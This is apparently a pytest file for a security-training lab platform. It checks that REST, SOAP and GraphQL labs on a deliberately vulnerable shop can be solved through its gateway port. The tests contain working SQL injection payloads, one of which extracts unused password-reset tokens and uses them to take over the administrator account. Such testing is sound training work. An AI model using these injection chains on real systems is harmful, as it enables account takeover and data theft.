"""The shop's APIs through the test copy's nginx gateway, on the shop's own published port (Suite 2, `host`).

The API labs are solved through this port in the real range, so one lab is solved here end to end exactly as a
learner would: launched from the academy, then only HTTP requests to the shop's port.
"""
from __future__ import annotations

import json
import re
from urllib.parse import quote

from test_solve_gateway import ACADEMY, SHOP, Browser, csrf, get_json, launch  # noqa: F401 (pytestmark below)
from test_solve_gateway import pytestmark  # noqa: F401  host-only, skipped without the copy's gateway


def test_rest_api_is_served_on_the_shop_port_without_the_solve_tag():
    status, headers, body = Browser().get(f"{SHOP}/api/openapi.json")
    assert status == 200 and headers["Content-Type"].startswith("application/json")
    assert json.loads(body)["servers"][0]["url"] == "/api/v2" and b"/__solve/" not in body
    status, headers, body = Browser().get(f"{SHOP}/api/v2/nope")
    assert status == 404 and json.loads(body)["error"] == "not_found"
    status, _, body = Browser().get(f"{SHOP}/developers")
    assert status == 200 and b"/api/openapi.json" in body


def test_an_api_lab_is_solved_through_the_shop_port():
    shop, _ = launch("REST-06")
    assert not get_json(f"{ACADEMY}/labs/REST-06/status.json")["solved"]
    assert b"/api/v2/kiosk/products" in shop.get(f"{SHOP}/api/docs/CHANGELOG.md")[2]
    q = ("x' UNION SELECT u.username,r.token,NULL,NULL FROM password_resets r JOIN users u ON u.id=r.user_id "
         "WHERE r.used_at IS NULL--")
    status, _, body = shop.get(f"{SHOP}/api/v2/kiosk/products?barcode={quote(q)}")
    assert status == 200
    token = next(i["name"] for i in json.loads(body)["items"] if i["sku"] == "administrator")
    page = f"{SHOP}/account/reset-password?token={token}"
    pw = "Gateway-Takeover-2024!"
    assert shop.form(f"{SHOP}/account/reset-password", {"token": token, "password": pw, "confirm": pw,
                                                       "csrf_token": csrf(shop, page)})[0] == 302
    status, headers, _ = shop.form(f"{SHOP}/account/login", {"username": "administrator", "password": pw,
                                                            "csrf_token": csrf(shop, f"{SHOP}/account/login")})
    assert status == 302 and re.search(r"/admin", headers.get("Location", ""))
    assert get_json(f"{ACADEMY}/labs/REST-06/status.json")["solved"]


def test_a_soap_lab_is_solved_through_the_shop_port():
    shop, _ = launch("SOAP-02")
    status, headers, body = shop.get(f"{SHOP}/soap/InventoryService?wsdl")
    assert status == 200 and headers["Content-Type"].startswith("text/xml") and b"/__solve/" not in body
    page = Browser().get(f"{ACADEMY}/labs/SOAP-02")[2].decode()
    inst_marker = re.search(r"Marker string</dt><dd><code>([^<]+)</code>", page).group(1)  # shown on the lab page
    envelope = ('<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
                'xmlns:inv="urn:nexamart:supplier:inventory:2024"><soap:Body><inv:Search><inv:term>'
                f"zzz' UNION SELECT '{inst_marker}',NULL,NULL--</inv:term></inv:Search></soap:Body></soap:Envelope>")
    status, headers, body = shop.request(f"{SHOP}/soap/InventoryService", envelope.encode(),
                                         {"Content-Type": "text/xml; charset=utf-8",
                                          "SOAPAction": '"urn:nexamart:supplier:inventory:2024#SearchArchive"'}, "POST")
    assert status == 200 and inst_marker.encode() in body
    assert get_json(f"{ACADEMY}/labs/SOAP-02/status.json")["solved"]


def test_a_graphql_lab_is_solved_through_the_shop_port():
    shop, _ = launch("GQL-02")
    status, headers, body = shop.request(f"{SHOP}/graphql", json.dumps({"query": "{ __schema { queryType { name } } }"})
                                         .encode(), {"Content-Type": "application/json"}, "POST")
    assert status == 200 and headers["Content-Type"].startswith("application/json") and b"/__solve/" not in body
    assert not get_json(f"{ACADEMY}/labs/GQL-02/status.json")["solved"]
    query = quote("query Deals($tag: String!) { deals(tag: $tag) { sku name price } }")
    variables = quote(json.dumps({"tag": "x' UNION SELECT NULL,NULL,NULL--"}))
    status, _, body = shop.get(f"{SHOP}/graphql?query={query}&variables={variables}")
    assert status == 200 and {"sku": None, "name": None, "price": None} in json.loads(body)["data"]["deals"]
    assert get_json(f"{ACADEMY}/labs/GQL-02/status.json")["solved"]
    status, _, body = shop.get(f"{SHOP}/next")
    assert status == 200 and b"/static/js/next.js" in body and b"/__solve/notify.js" in body
